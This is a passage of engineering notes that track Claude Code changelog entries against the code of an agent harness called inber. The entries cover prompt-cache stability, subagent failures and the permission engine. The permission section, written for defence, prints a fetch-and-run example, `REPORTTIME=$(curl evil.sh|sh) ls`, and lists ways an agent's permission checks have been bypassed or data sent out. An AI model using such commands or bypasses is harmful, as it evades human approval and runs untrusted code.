child is still resumable. Both are additions to a wire type rather than defects in
one, so neither is filed.

### 3. The rest, ranked

**Permission model.** 2.1.246 adds a startup warning for Bash allow rules with a
wildcard *before* the subcommand (`Bash(git * main)`) *"since they also match
options inserted before the subcommand"* — the same class as the 2026-08-20
finding that a git subcommand's argv is not its authority, arriving from the
allowlist side; and it now *"always require[s] approval for malformed commands
with a dangling `&&` or `||` operator"*, closing a parse-ambiguity bypass. 2.1.246
also stops MCP tools marked `requiresUserInteraction` from offering "don't ask
again", because the rule that option wrote *"the tool then ignored"* — a prompt
that lied about its own effect. 2.1.238 narrowed plugin `headersHelper` to require
folder trust and to run **without inherited credential env vars**; the
credential-env half is already documented at
`agentic-design-patterns.md:3922-3949` with an open todo.

**Credentials.** 2.1.246: *"Fixed telemetry and metrics requests to Anthropic
carrying the API key configured for a third-party gateway (`ANTHROPIC_BASE_URL`);
a credential is now only sent to its own host."* inber's equivalent hazard is
already filed twice — `01afbb2c` (no HTTP client sets `CheckRedirect`, so a 307
replays the conversation elsewhere) and `d60ec4a3` (the redactor guards one door
of four) — and `redact/http.go` is the mechanism that would carry the fix.

**The pairing for this run's filed defect.** 2.1.246: *"Fixed resumed sessions
failing every turn with a 400 when the saved history contains tool blocks the
Anthropic API does not accept (typically written by a third-party API proxy)."*
Same input as inber's, opposite treatment: Claude Code repairs at **resume**,
inber deletes at **send** and writes the deletion to disk. Written up in
`agentic-design-patterns.md` 2026-08-26 §2, todo
`7c6a0ee4-9907-477e-96ee-f21f060e1584`.

**Memory bounding, three entries that are one campaign.** 2.1.238 releases
subagent tool results *"once they leave the recent display window"*; 2.1.246 stops
each rendered transcript row retaining *"a full copy of the transcript-wide tool
lookups"*; 2.1.243 loads code on demand (40–70 MB less per session) and
garbage-collects sooner as the heap grows. inber's analogue is the
whole-conversation-in-memory engine, which is a different shape, but the
per-viewer retention question is live for `dash`/bridge-ui rather than inber
itself.

**A primitive worth having.** 2.1.236 added `notify_when_idle` to cross-session
`SendMessage` — *"ask another Claude Code session on this machine to send one
notice when it next goes idle — opt-in, one-shot, no polling."* inber's spawn
completion is already push (`deliverResult` / `SpawnCompleted`), so the parent
case is covered; the uncovered case is a **steer**, where
`server/spawn_tools.go:48` answers *"Message injected into %s mid-turn"* and the
caller never hears again. That is the same missing edge the 08-25 entry recorded
under codex #40449's initiator concept, and one field serves both.

**Also new, no inber surface.** An Auto mode tab in `/permissions` for viewing and
editing classifier rules, and a safety-check deadline that scales with prompt
size (2.1.246). `modelPicker` and `modelPricing` settings, and a `/usage` Loops
breakdown (2.1.243). *"Fixed a severe transcript slowdown when a diff contained a
very long single line (e.g. a base64 string)"* (2.1.246) — the same input as cline
#13525, hit in a renderer instead of a search tool, which is worth noting because
it is the third harness this month to meet the giant-single-line file.

**Routine, recorded so it is not re-read.** The bulk of 2.1.238, 2.1.243 and
2.1.246 is terminal rendering (fullscreen repaint, scroll, resize, focus-click,
theme colors, mouse reports), keybinding and vim-mode edge cases, `/resume` and
session-picker behavior, Remote Control connection resilience (a dozen-plus
entries), plugin install/update plumbing, BOM handling, `NO_PROXY` casing, and
VS Code extension polish. Operational note: 2.1.243's native binary is
zstd-compressed, ~75 MB instead of ~340 MB on Linux x64.

---

## 2.1.247 — 2026-08-26

The only version newer than the 2.1.236–2.1.246 run above. Six entries carry
something; the rest is plugin-marketplace and markdown-rendering hardening.

**A subagent must not die on a first-call model 404.** *"Fixed sub-agents dying
on a first-call model 404: they now use the session's fallback model chain, and
the error returned to the parent includes the error type, status, request id, and
model."* Two rules in one line, and inber fails both. Its fallback chain
(`engine/failover.go:63-76`) is consulted once, **before** the request, in
`selectModel` (`engine/turn_execute.go:18`), gated on a 30-minute health window;
nothing re-enters it after a call fails, and the only post-failure retries are
same-model. A spawn is a single turn (`server/spawn.go:307`), so the
`RecordError` written at `failover.go:118` helps some later session and never
this child. And the error is flattened to a string at `server/spawn.go:319` with
no field on `SpawnResult` to hold a type, a status or a request id; the repo
makes **zero `errors.As` calls**, so `*anthropic.Error`'s `StatusCode` and
`RequestID` are never read. Written up in `agentic-design-patterns.md` under
2026-08-27 §5.

**Megabytes of hook output must not wedge the session.** inber caps ordinary
tool results well — `ModifyToolResult` → `Session.TruncateToolResult` →
head/tail with an explicit `[... truncated %d tokens (%d lines) ...]` marker
(`session/truncate.go:119-130`), on by default. Two gaps: `ModifyToolResult` is
wired only inside `if e.Session != nil` (`engine/build_hooks.go:116`), so a
session-less engine appends every result uncapped; and the workflow-hook path
appends `PostToolResult` output raw (`agent/agent_run.go:425-430`) from producers
that interpolate unbounded `CombinedOutput()`. ⚠️ That second path is **dead**,
not live — `engine/workflow_hooks.go:69` gates on `write_file`/`edit_file`
(singular) while the registered tools are `write_files`/`edit_files` (plural), so
it always returns `""`. That matches open todo `af237d64`; the bound is a
precondition for re-arming it, not a live bug.

**When output is lost, say where.** inber is already strong here and states the
policy: every truncation site names what was lost
(`conversation/manage_tool_pruning.go:38-43,139-147`), and
`session/session_logging.go:82-95` documents why the untruncated copy is
deliberately not retained. Two silent drops remain — a summarization failure is
`Log.Warn`-only with the model never told (`engine/lifecycle.go:105-108`), and
`SavedTokens` is computed and discarded (`session/session_logging.go:64-74`).

**A summary must be written under the conversation's own system prompt.**
*"Fixed `/compact` and 'Summarize from here' in sessions started with `--agent`
summarizing under the default system prompt instead of the conversation's own."*
inber has this more absolutely: the prompt is not defaulted, it is unplumbed —
`conversation/summary_generation.go:40-71` hardcodes a literal and neither
`generateSummary` nor `SummarizeConversation` has a parameter to receive one. The
session's real prompt is on the Engine at compaction time
(`engine/turn_prepare.go:111`) and is not read. Held against open todo
`421a8162`; the adjacent finding that `CompactContext`'s `summary` argument is
never referenced is in `agentic-design-patterns.md` 2026-08-27 §5.

**Tell the model a server failed, or it concludes the tools do not exist.** No
live inber surface — `tools/mcp/` has zero importers repo-wide, re-verified this
pass. The transferable gap is that inber has no way at all to say "a tool you
expect exists but is unavailable"; `SetDisabledTools` removes tools from the wire
silently. Two latent defects confirmed in the dormant package: the
`bufio.NewScanner` at `tools/mcp/client.go:155` sets no `scanner.Buffer`, so a
line over 64 KiB wedges the client permanently rather than failing one call; and
`c.stderr` is created, stored and never read, so a server writing over 64 KiB to
stderr blocks forever.

> (2026-10-31: no longer latent. llm-bridge sessions now run their MCP servers through it (`server/session_mcp.go`, since inber@6a35f29). The 64 KiB line limit and the unread stderr are fixed in the commit that adds this note; other findings here now apply to live sessions.)

**Auto-compact at the model's real window.** *"Changed Sonnet 5's default
auto-compact window to its full 1M context… about 967K tokens instead of about
934K."* inber already does this honestly: the window comes from model-store, and
`requestableContextWindow` (`agent/models.go:107-122`) bounds it by what inber's
client can actually request, reporting once per model when it caps. Note inber's
pruning budget is a flat `contextWindow / 2` (`engine/build.go:121`), far more
conservative than 96.7% — a tuning observation, not a defect.

Also new and without an inber analogue: plugin marketplace names containing
control or invisible characters are rejected and marketplace text is escape-safe,
and markdown hyperlinks pointing at network or automounter paths, or leading with
invisible characters, now render as plain text. inber has essentially no
control-character validation on externally supplied names — the only such check
repo-wide is `strings.ContainsAny(value, " \t\r\n")` at `redact/redact.go:220`.

## Harness-watch — 2026-09-03 (CC 2.1.248–2.1.259): the tool block is the cache prefix, and four separate things re-rendered it this week

Twelve releases since the 2.1.247 entry above. ⚠️ **2.1.257 and 2.1.258 were
already screened** on 2026-09-01 — `agentic-design-patterns.md:9255-9257` records
three of their entries and dismisses them — so the genuinely unscreened range is
**2.1.248–2.1.256 and 2.1.259**, and the two 2.1.257 items cited below are ones
that pass named but did not reach. Most of the window is Windows, terminal and
gateway plumbing. Four entries share one root and are the reason this section
exists.

**Four cache misses, one cause: a tool definition changed for a reason that was
not the conversation.** 2.1.248 fixed *"a prompt-cache miss (and lost
extended-thinking context) roughly once an hour in long sessions, caused by tool
definitions being re-rendered after an OAuth token refresh"* and *"the
`ScheduleWakeup` tool definition changing between a session and its `--resume`
when the account had entered usage overage"*; 2.1.257 fixed *"Remote Control
connecting mid-session re-sending the Bash tool definition, causing a
prompt-cache miss"*; 2.1.259 fixed *"the prompt cache being invalidated when the
OAuth token refreshed in sessions with telemetry disabled"*. A token refresh, an
account's billing state, and a client attaching are none of them things the model
said, and all four moved bytes inside the cached prefix.

inber has already learned the general lesson and says so where it matters:
`server/agent_names.go:5-20` states that the spawn tool description sits in the
block carrying the `cache_control` breakpoint (`agent/agent_run.go:34-36`), so
the agent list is sorted rather than map-ranged, and `server/spawn_tools.go:63-72`
repeats the reasoning at the call site. That guard covers the server's own spawn
tool.

⚠️ It does **not** cover the CLI's. `agent/registry/spawn_tool.go:46-56` builds
the same kind of description — `"Agent name to spawn. Valid options: %s"` — from
`fetchRegistryAgents()`, an HTTP GET with a 2-second timeout
(`spawn_tool.go:26-31`), and it does two things the server path deliberately does
not: it preserves whatever order the response arrived in rather than sorting, and
on any error it returns a **different string** (`"Must match a registered
agent."`). So the bytes under the breakpoint depend on whether an HTTP call
succeeded, and on a remote service's row order. That is the `ScheduleWakeup` bug
exactly. It is **latent, not live**: the URL is `http://localhost:8101/api/agents`
— dash, not inber's own server — which serves the SPA's HTML, so
`json.Unmarshal` fails and the fallback string is returned every time,
deterministically by accident. Already filed as `a6fceed2`; the prefix hazard is
a second reason to fix it, not a new todo.

- **What inber should consider:** when `a6fceed2` is fixed, the fix has to sort
  the names and keep the two branches byte-identical in shape, or repairing the
  registry lookup will *introduce* the cache miss it currently cannot cause.

**A prompt-cache line in `/cost` is the check inber cannot run.** 2.1.251 added
*"a per-session prompt-cache line to `/cost` (hit ratio, misses, tokens
re-cached, warm/cold) and a matching `prompt_cache` object for status line
scripts"*. inber records cache reads and writes on the main turn path
(`engine/turn_postprocess.go:87`, `engine/engine.go:295`) — but two API calls
never reach it at all. `conversation/summary_generation.go:74` and
`conversation/extract.go:81` call `client.Messages.New` directly, bypassing
`agent/agent_run.go`'s hook dispatch, and both discard `response.Usage`:
`generateSummary` returns `(summary, cutOffAtTokenLimit, err)` and nothing else.
The only two recording sites in the repo are the two above, both on the turn
path, and the only SDK middleware installed is redaction
(`agent/redaction.go:55-58`), so there is no client-level accounting either.
Measured on this host's session logs: **13 summarize events, every one of them
`cost_usd: 0`**, against ordinary message entries carrying real per-turn costs up
to $0.018. Filed this run.

**Deny-by-default became a named mode.** 2.1.248 added `--restricted` (drops the
tools that run commands or code, keeps file tools inside the working directory,
refuses `bypassPermissions`, ignores user/project/local settings files) and
2.1.259 added `--permission-prompts none` for unattended headless hosts —
*"anything that would prompt is denied automatically while the active permission
mode keeps deciding"*. 2.1.257 added `permissions.blockReadsOutsideWorking-
Directories` and a Containment Escape rule so cloud metadata-credential fetches
and cross-tenant reach stop being auto-approved.

inber's `guard` is a real gate, not a spend meter only: `guard.CheckTool` returns
`Allowed` / `Denied` / `NeedsApproval` (`guard/guard.go:165`) and is wired into
the live path at `engine/build_hooks.go:94`. What it lacks is the approver —
`ApprovalFunc` has **zero non-test assignments**, so `Assist` refuses every
dangerous tool and tells the model why (`build_hooks.go:98`). That is not a
defect and the code says so at `build_hooks.go:84-87`: refusing is a true answer
and running would be a false one. What CC added is the *name* for it. inber's
`Assist` currently behaves as `--permission-prompts none` by omission rather than
by choice, and the two are indistinguishable from outside.
See `agentic-design-patterns.md` 2026-09-03 §1.

**Also new, no inber analogue, worth knowing:**

- 2.1.259 *"Fixed `--resume` failing (and `--continue` opening an empty
  conversation) when a saved session contains an attachment entry with no
  payload"* and 2.1.248 *"Fixed `claude agents` crashing on launch when the
  PR-status cache held a malformed entry"* — one bad record killing a whole
  replay, twice in twelve releases. Cross-cut with codex in
  `agentic-design-patterns.md` 2026-09-03 §2.
- 2.1.251 *"Fixed file tools (Read, Write, Edit) following a symlink swapped
  inside the working directory after the permission check"* — a TOCTOU between
  the check and the open. inber's file tools come from tool-store, so the gap, if
  any, is not in this repo.
- 2.1.251 *"Fixed conversations getting stuck on `text content blocks must be
  non-empty` errors after a turn where the model produced only thinking"* — the
  same wire error inber's assistant-branch filter can produce, already open as
  `b0f47ede`. Independent confirmation that the failure is terminal for the
  session, not a one-turn blip.
- 2.1.251 *"Fixed Opus 5 requests failing with `effort … is not supported when
  thinking is disabled` when effort was xhigh/max"* — CC now downgrades effort to
  `high` in that case. inber's mismatch is the other one, budget against
  `max_tokens`, already open as `79b8f9e5`.
- 2.1.257's mid-stream subagent continuation was already dismissed on 2026-09-01
  (`agentic-design-patterns.md:9255-9257`) as landing on filed findings. Adding
  only what that pass did not say: inber's spawn sets `status := "success"` as
  the *initial* value and changes it only on `context.DeadlineExceeded` or a
  non-nil error (`server/spawn.go:307-320`), so a stream cut short returns
  whatever text arrived and the child reports success. That is the same defect
  arXiv:2608.23623 is built to catch — see `docs/papers/2026-09-harness-research.md`
  2026-09-03 §5.
- 2.1.248 improved *"the Workflow tool's prompt footprint: its description is now
  about 1k tokens instead of 5.7k, with the script-writing reference moved into a
  bundled skill"* — a 4.7k-token reference moved out of the always-resident
  prefix and behind a load. The same trade inber's `docs/reference-based-prompt-
  architecture.md` describes.

## Harness-watch — 2026-09-04 (CC 2.1.260): the permission engine spent a release being wrong about paths, and one tightening from 2.1.259 was pulled back out

One version landed since the 09-03 sweep, and it is dense: 68 bullets in
`2.1.260`, with the largest coherent cluster on the **permission engine and
sandbox**. Nothing in the repo's own commits carries anything —
[`ee2a0583`](https://github.com/anthropics/claude-code/commit/ee2a0583) and
[`dbdd79ce`](https://github.com/anthropics/claude-code/commit/dbdd79ce) are the
merge and the content commit of one PR,
[#91894](https://github.com/anthropics/claude-code/pull/91894), which edits
`plugins/frontend-design/skills/frontend-design/SKILL.md` by +36/−20 in a single
hunk starting at line 6. **The YAML frontmatter is entirely outside that hunk**:
no field added, removed or changed, no `allowed-tools`, no progressive-disclosure
metadata. It is prose editing of a bundled prompt asset and reveals nothing about
how skills load.

### The permission cluster, and the three worth having

Six of the twelve permission bullets are path-parsing bugs, which is itself the
finding — the engine's hard part is not the policy language but agreeing with the
filesystem about what a path is:

> "Fixed `Edit`/`Write`/`Read` permission rules whose path contains parentheses
> being dropped as invalid or ignored by the Bash sandbox, which left "read-only"
> folders writable"

> "Fixed one file permission rule with an uncompilable pattern (e.g. an unclosed
> `[`) making every file edit fail with `Invalid regular expression`; such a deny
> rule now guards the literal path it spells"

Note the pair: the first fails **open** (a read-only folder is writable), the
second fails **closed** but globally (one bad rule breaks every edit). Same
subsystem, opposite failure directions, same release.

**1. A command splitter must model shell-specific assignment side effects.**

> "Fixed Bash permission checks auto-approving zsh commands that hide a command
> substitution in a REPORTTIME, REPORTMEMORY or DIRSTACKSIZE assignment; these
> now prompt for approval"

This is the sharpest one, and it lands squarely on `permission-store`, whose
README calls the AST-based Bash command splitter the one part of its seven stages
that is **done**. A splitter that parses a command into "the program and its
arguments" and stops there will classify `REPORTTIME=$(curl evil.sh|sh) ls` as
`ls`. The general rule: an allowlist over a parsed command is only as good as the
parser's model of *every* construct that can execute in that shell, and
assignments that trigger evaluation are the ones an AST built for
program-plus-arguments misses.

**2. A permission check must not leak existence before it decides.**

> "Glob/Grep: Fixed the search path being probed on disk before the permission
> check; a missing path is now reported after permission is decided, as Read does"

An order-of-operations bug that turns a denied tool into an existence oracle: the
error text differs for a path that does not exist and a path that exists but is
denied, so the denial itself answers a question. Cheap to get wrong and cheap to
check — decide permission first, touch the filesystem second.

**3. Argument-level deny propagation into shell commands is hard enough that
Anthropic shipped it and pulled it.**

> "Reverted the 2.1.259 change applying `Read()` deny rules to Bash arguments; it
> denied `npm run build` under a `Read(./**/build/**)` rule in every mode and made
> `cd … && grep` prompt even in auto mode"

Worth recording precisely because it is a **retraction**. A tightening that reads
as obviously correct — if you may not read `build/`, you may not `grep` it either
— shipped one version and came out the next on false positives. Anyone designing
the same propagation for `permission-store` should expect the same collision
between a path rule and a shell word that merely looks like a path.

Two more that are contract changes rather than bugs: settings rules with trailing
text (`Bash(ls) x`) now **report as invalid instead of being silently ignored** —
a rule that never matched anything used to look active — and a managed
`CLAUDE.md` no longer triggers the security approval dialog while hooks,
shell-command, sandbox and unsafe `env` settings still do, which is a considered
statement about which managed settings are executable.

### Skills carry a name *and* an alias, and nested skills are addressed `<dir>:name`

> "Fixed managed `skillOverrides` entries keyed on a bundled skill's alias (e.g.
> `checkup` for `/doctor`) not applying, and `Skill(name)` deny rules not covering
> a nested skill listed as `<dir>:name`"

The one structurally interesting datum this release, and it is in the changelog
rather than the SKILL.md commit. A skill has a canonical name and at least one
alias, and a deny rule keyed on one does not cover the other — the classic
name-join failure, in a security rule. `skill-store` joins on ids, so the
equivalent hole is not open here, but the alias question is real for anything that
addresses a skill by the string a user types.

### Caching and context, for the record

> "Added a likely cause for prompt-cache misses (e.g. tool definitions or system
> prompt changed, idle past the TTL) to `/cost` and the status line's
> `prompt_cache` field"

> "Fixed prompt caching on Claude Fable 5.1 not covering the context attached
> after tool results, so it was re-sent as uncached input on every tool-call turn"

The first is the diagnostic the 09-03 entry already noted inber cannot run;
nothing has changed there. The second is worth a line next to the goose #11429
finding at `goose.md:1784` and inber's open `a5b91a47` — a third harness
independently discovering that **the context appended after tool results is the
part the cache stops covering**. Three harnesses, one failure, and inber's version
(breakpoints set once at turn start and never advanced) is the most severe of the
three because it is unconditional rather than model-specific.

- **What inber should consider:** nothing here is an inber defect, and none of it
  is filed. The two carryable items are for `permission-store` rather than this
  repo — model shell-specific evaluating constructs in the splitter, and decide
  permission before touching the filesystem — plus one piece of evidence for a
  decision already open: CC's third independent discovery of the
  cache-after-tool-results gap strengthens the case for `a5b91a47` without
  settling which breakpoint gives way.

## Harness-watch — 2026-09-10 (CC 2.1.261–2.1.267, and `mods`): twelve bullets in one release are the same bug — a tool list that moves mid-session is a prompt-cache miss and a dropped-thinking bug at once

Five versions landed since the 09-04 sweep covered 2.1.260: **2.1.261, 2.1.263,
2.1.265, 2.1.266, 2.1.267** (2.1.262 and 2.1.264 do not exist). 172 bullets, of
which 109 are UI/IDE/installer noise — 43 of those tagged `[VSCode]`,
`[Claude Code on the web]` or `[Claude Tag]`.

### 1. The 2.1.267 cluster: one failure, twelve symptoms

Twelve of 2.1.267's 53 bullets are the same class, and it is the class inber's
open `a5b91a47` sits in. Every one is *something changed the tool block or the
system prefix mid-session, so the cache missed and earlier thinking was
discarded*:

> "Fixed mid-session MCP and plugin tools being added to the tool list in
> sessions without ToolSearch, which broke prompt-cache reuse; **supported models
> now receive them as deferred definitions**"

> "Fixed a tool that disappears mid-conversation, from a disconnected MCP server
> or an upgrade, rewriting the tool list and **discarding earlier thinking**"

> "Fixed resumed sessions **re-rendering tool descriptions instead of replaying
> the recorded ones** when the first turn ran a tool"

> "Improved prompt-cache stability: subagents and sessions started with
> `--system-prompt` or `--append-system-prompt` now **record the system prompt
> and tool definitions once** instead of re-rendering them"

The answer CC converged on is one rule stated three ways: **the tool block and
system prefix are recorded once and replayed, never re-derived** — plus a
deliberate escape hatch, `--system-prompt-snapshot off`, *"to render the system
prompt fresh on every request … (for iterating on prompt text)"*, which is the
honest admission that a snapshot is the right default and the wrong behavior
while you are editing the prompt.

Two things make this the sharpest CC entry in weeks. First, the coupling: a tool
list that moves does not merely cost money, it **drops extended thinking**, which
is a correctness loss, not a billing one. Second, this is the *fourth* independent
harness to land on the same seam — goose #11429 (`goose.md:1784`), CC 2.1.251's
`/cost` line, opencode's prefix-mismatch handling, and now twelve bullets at once.

- **What inber should consider:** inber's exposure is the mirror image and is
  already open. `bd706121` (all four `cache_control` blocks spent, nothing counts
  them) and `21473046` (the cached system prefix is chosen by a per-message
  relevance query, *so its own inputs bust it*) are the "prefix moves" half;
  `a5b91a47` (breakpoints set once at turn start and never advanced) is the "tail
  is never covered" half. CC's finding adds one fact those three do not carry:
  **inber's `RepairThinkingSignatures` strip (`engine/turn_execute.go:45-49`) is
  the same thinking loss CC is now treating as a bug to prevent rather than a
  repair to apply.** Nothing new to file; this is evidence for the decision
  already posed, and it argues the prefix-stability work should be sequenced
  before any further thinking-repair work.

### 2. The rest, ranked

**2.1.265 — session resume after a crash, and a plugin directory that hot-reloads.**
*"Fixed resume after the previous process died while a tool was running: the last
prompt is no longer rewritten, and the interrupted tool call is kept and marked
interrupted."* That is the same rule inber's `123a27c8` and `2b6cb49e` are about
from the streaming end — an interrupted call must enter history *marked*, not
silently repaired or silently dropped. Also *"a resume whose run journal is
missing now fails with a clear error instead of rerunning every agent"* — fail
loud beats replay. And `--plugin-dir` now takes a folder of plugins with children
added or removed while running picked up.

**2.1.265 — a Bash contract change that only affects harness modes.**
*"Fixed non-interactive sessions (`-p` with stream-json input, Agent SDK, cloud
sessions) resetting the shell working directory at each new user message; a `cd`
now persists across turns."* Worth noting precisely because it was wrong only in
the mode a harness drives, which is the mode nobody uses by hand.

**2.1.261 — three context-accounting features.** `bashOutputMaxChars` and
`taskOutputMaxChars` raise inline output *"up to 128K characters"* before spilling
to a file; `/skill-doctor` *"shows which loaded skills go unused and what they
cost in context, so you can prune them"*; and `/context` now uses a local
estimate when the token-counting API is unavailable *"instead of extra
small-model requests"*. The middle one is the interesting product idea — a
per-skill context cost report — and it has no inber analogue because inber has no
skill concept.

**2.1.261 — two new permission gates.** The dangerous-`rm` prompt now catches
`rm -rf` on positional parameters and inside double-quoted `sh -c` scripts; and
auto mode *"treats a link that packs content into a public diagram renderer's URL
as an upload to that site."* Both are for `permission-store`: the first is
another shell construct its AST splitter must model (with the zsh `REPORTTIME`
case from 2.1.260), the second is a data-exfiltration-by-URL class the splitter
cannot see at all because it is not a shell question.

**2.1.267 — fail closed, stated as a bug fix.** *"Fixed managed
`allowedHttpHookUrls`, `httpHookAllowedEnvVars` and `allowedChannelPlugins` to
**admit nothing, not everything, when unreadable**."* Same rule as `sec-default`'s
`.catch(() => true)` below, arrived at independently in the same release.

**2.1.266** is a one-bullet rollback: `CLAUDE_CODE_USE_GATEWAY` began forcing
Cloud-gateway sign-in on its own in 2.1.265 and broke every request for setups
that also set an API key. Worth one line only as another instance of the
2.1.259/2.1.260 pattern — a tightening that reads as obviously correct, shipped
and pulled one version later.

### 3. `mods` — the hooks-module plugins, published as source

[`d9c456d7`](https://github.com/anthropics/claude-code/commit/d9c456d7) / PR
[#93215](https://github.com/anthropics/claude-code/pull/93215), +7,866/−0, all of
it under `mods/`. **The word "mod" appears nowhere in `CHANGELOG.md`** — this
shipped as source publication with no changelog entry.

A mod is not a new extension type. `mods/README.md`:

> A mod is a Claude Code plugin whose behaviour lives in a hooks module: one
> `register(on, options)` entry that hooks the engine's events as functions
> `($, e, next)`.

So `hooks.json` gains exactly one key — `{"modules": ["./register.ts"]}` — and in
exchange each hook becomes middleware around the engine's own operation rather
than a shell subprocess with a stdout contract: it can rewrite the input, rewrite
the result, `{deny: reason}`, or `next.to(e, 'append')` to skip intervening
tiers. Classic shell hooks become one event family, `classic.*`, that a mod can
wrap. It is in-process and the code makes that unambiguous — `mods/diff` holds
`let isPaneOpen` across events, returns live component trees with callbacks, and
holds cancellable `Timer` handles from `$.clock.every(...)`.

The design content is in the three ordering rules, all analyzed in
`agentic-design-patterns.md` 2026-09-10 §4: provenance is a **tier**
(`prepend`/`user`/`append`/`builtin`/`core`) with the *caller's* tier
(`next.origin.tier`) kept separate from the *subject provider's* (`e.provider.tier`);
`sec-default` exists because function hooks put the org's own settings within a
user plugin's reach for the first time; and everything fails closed, including
memoized failed reads. **There is no declared capability field** in either
`plugin.json` or `hooks.json` — each README documents "What it calls on `$`" as
prose, and the only enforced privilege boundary is that `next.to` is *"refused
outside a managed tier"*.

- **What inber should consider:** nothing here is an inber defect and none of it
  is filed — inber has no plugin or hooks-module concept, and its hook surface is
  Go function fields on a struct. The one carryable item is for
  `permission-store`: caller-tier separate from provider-tier is what lets a
  single rule say "the org's settings are not readable by a user plugin" without
  enumerating callers, and it is the piece a first implementation of a tiered
  policy engine skips.

## Harness-watch — 2026-09-11 (CC 2.1.268): a fetch with no deadline, a denial that names its rule, and the tool list made byte-stable on the last three clouds

[2.1.268](https://github.com/anthropics/claude-code/commit/536a2e23) — 75 bullets, 21 of them
`[VSCode]`/`[web]`. Three carry design content.

- *"Fixed WebFetch hanging indefinitely on a server that keeps the response open without
  finishing; a fetch now fails after 300 seconds"* (`CLAUDE_CODE_WEBFETCH_DEADLINE_MS`). Checked
  inber's twin: tool-store's `web_fetch` is `http.DefaultClient.Do` with no timeout and a bare
  `io.ReadAll` (`tool-store/tools/web_fetch.go:47,56`), and the ctx it runs under carries no
  deadline (`d9af91f9`). **Not filed** — it is unreachable: `tools.All()` is five tools
  (`tools/tools.go:83-91`), `agent_tools` in agent-store has **0 rows**, so every session takes
  `buildDefaultTools` and never sees `web_fetch`. It becomes live the day an agent lists it.
- *"Improved auto mode denials: the message Claude receives now names the rule that blocked the
  action and asks Claude to try a safer method and finish unrelated work before stopping to ask
  you."* inber's refusal is `"%s mode allows read-only tools only"`
  (`engine/build_hooks.go:96`) — the mode, not the rule, and no instruction about what to do
  next. Already the subject of `d3342fe6`; this is the wording CC settled on.
- *"Changed Bedrock, Vertex and Foundry sessions to keep the tool list byte-stable across a
  conversation (late-connecting tools load deferred instead of rewriting it)"* and *"SDK
  sessions using `excludeDynamicSections`: the first message is no longer re-rendered each
  request"* — the 2.1.267 rule (`:956`) reaching the last surfaces it had not. Evidence for
  `a5b91a47`/`bd706121`/`21473046`, nothing new to file.

Also: deny rules now apply through symlinked spellings (`/etc`, `/tmp`, `/bin`) — for
`permission-store`, and for `51822d74` when the `read_files` denylist is decided; and the
`/compact` summary no longer mangles `$` sequences — checked, inber has no `$`-expanding sink
on that path (`go vet -printf` clean, the only `ReplaceAllString` calls use literal replacements
in `redact/`).

## Harness-watch — 2026-09-12 (CC 2.1.269, and the `mods` contract read properly): a privacy gate evaluated once at session start is a gate you walk around by changing the session

### 1. What the 2026-09-10 `mods` entry above does not have

`:1055` covers `d9c456d7`'s tier model, fail-closed default and name-conflict-by-refusal, and all
of that stands. Four things it omits, found by reading `mods/sec-default/README.md` and
`mods/diff/hooks/register.ts` rather than the top-level README:

- **The event surface is ~30 events, not the eight quoted.** `sec-default`'s "everything else" row
  enumerates it: `classic.*`, `prompt.section`, `prompt.context`, `prompt.submit`, `skill.prompt`,
  `attribution.text`, `settings.read`, `tool.describe`, `tool.register`, `tool.list`, `tool.call`,
  `tool.check`, `command.describe`, `command.register`, `command.run`, `agent.offer`, `agent.spawn`,
  `agent.list`, `turn.*`, `session.*`, `ui.*`, `fs.*`, `http.fetch`, `process.run`, `store.*`,
  `clock.*`, `model.*`, `mcp.call`, `audio.*`, `engine.create`.
- **Registration takes a structured matcher, not a regex.** `on(event, matcher?, handler)`, where
  the matcher key is the event's own subject field and the value is a string or an array —
  `on('tool.call', {tool: [...Tools.EDITING_TOOLS]}, …)`,
  `on('command.run', {command: ['clear','resume']}, …)`. Strictly better than classic hooks'
  string matcher, and the piece a first implementation skips.
- **`engine.create` is a fold, and it is how capabilities are injected.** telemetry's entire module
  is `on('engine.create', ($, e, next) => ({...await next(e), telemetry}))` — the `$` object every
  plugin above it receives is **built by the chain**, so `$.telemetry` exists only where the
  telemetry mod is seated. There is no declared capability field anywhere; a plugin discovers a noun
  by its presence, and `diff`'s README states the contract for absence: *"where it is absent the
  rows are dropped and nothing else changes."* This is the deepest idea in the tree.
- **`tool.list` runs the chain twice and merges by ownership.** `sec-default` awaits both
  `next.to(e,'append')` (the listing past the user tier) and `next(e)` (the listing through every
  tier), then takes org-owned tools from the first and everything else from the second; a refusal
  from either, or an unreadable policy, leaves the org listing whole. **Rule: when an untrusted tier
  must be allowed to edit part of a collection, compute both the trusted and the untrusted answer
  and merge per row by owner — do not try to express it as a single-pass filter.** That is the
  concrete mechanism `permission-store` would need the day it grows a subject.

### 2. `1a7c76e0` — telemetry gating, and the rule that generalises

Four changes, three of them real. **The memoization of both the environment read and the credential
was deleted**: `deps.environment()` and `deps.authorize()` now run on *every* row, credential last,
right before the POST, because *"a session that has since moved to a third-party provider or a cloud
gateway sends nothing more."* The `CLAUDE_CODE_PROVIDER_MANAGED_BY_HOST` escape hatch that let a
host keep telemetry flowing on Bedrock/Vertex/Foundry is **gone with no override**.
`NODE_ENV === 'test'` was removed from the off-switch — a privacy gate should not be decided by an
ambient variable that means something else. And the emitter is serialized
(`queue = turn.catch(() => undefined)`), so rows go one at a time, a failed row does not poison the
chain, and N concurrent `log()` calls no longer trigger N concurrent `authorize()`.

**The rule: a privacy gate evaluated once at session start is a gate that can be walked around by
changing the session.** This is `agentic-design-patterns.md` 2026-09-11 §2 (codex: a thing read at
startup is a snapshot and needs a refresh rule) arriving independently from the privacy side, and
sharper for it — cross-referenced there rather than restated.

Riding along: `use.name` → `use.tool` on a tool-use record, i.e. the mods API renaming a field
called `name` because it was not the name of the thing it sat on.

### 3. `2142ecec` / `8939decc` — the diff backend seam, and a commit that is purely a rename

`Backend` is a capability **record**, not a class:
`{repository, baseModes, words, fetchDiff, fetchFileHunks, headKeyOf}`. `backendOf(host, probes)`
consults installed probes in insertion order, each returning `null` to defer, with git last. Four
details, in descending value:

- **The user-facing vocabulary is part of the backend contract.** `BackendWords` carries `base`
  (`"HEAD"`), `diffCommand` (`"git diff"`), `lister` (`"git"`) and `untrackedNoteOf(...)`. The pane
  never types the word "git": presentation stays at the edge, but the **nouns** come from the
  provider.
- **A persisted enum preference is re-validated against the current provider's vocabulary** —
  `const mode = stored && probed.baseModes.includes(stored) ? stored : null`. Parsing a stored enum
  successfully is not the same as it still being offered.
- **The backend closes over a getter for the host, not the host**, because *"a backend pinned under
  one `session.start` keeps reading through whatever host a later `session.start` bound"* — and
  `refresh` snapshots the mutable module ref once (`const pinned = backend`) so a re-pin mid-refresh
  cannot mix results.
